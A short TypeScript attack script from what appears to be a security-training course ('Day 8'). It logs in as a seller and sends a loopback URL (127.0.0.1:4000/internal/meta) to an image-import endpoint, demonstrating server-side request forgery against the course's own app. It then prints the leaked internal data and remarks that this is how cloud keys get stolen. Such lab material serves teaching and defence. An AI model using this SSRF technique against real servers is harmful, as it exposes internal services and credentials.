// Day 8 · Break it: point "import image from link" at an internal address (SSRF).
// Usage: npm run attack:day08-ssrf
import { start } from "./lib";
import { loginAs, request } from "../checks/lib/http";

async function main() {
  start("Day 8 · SSRF through image import");
  const seller = await loginAs("seller");
  const url = "http://127.0.0.1:4000/internal/meta";
  const reply = await request("/api/uploads/from-url", { method: "POST", body: { url }, session: seller, timeoutMs: 10000 });
  console.log(`Imported ${url} → ${reply.status}\n`);
  console.log(reply.json?.preview ?? reply.text);
  console.log("\nThe server fetched a private address and showed us its secrets. On a cloud server this is how keys get stolen.");
  process.exit(0);
}

main();
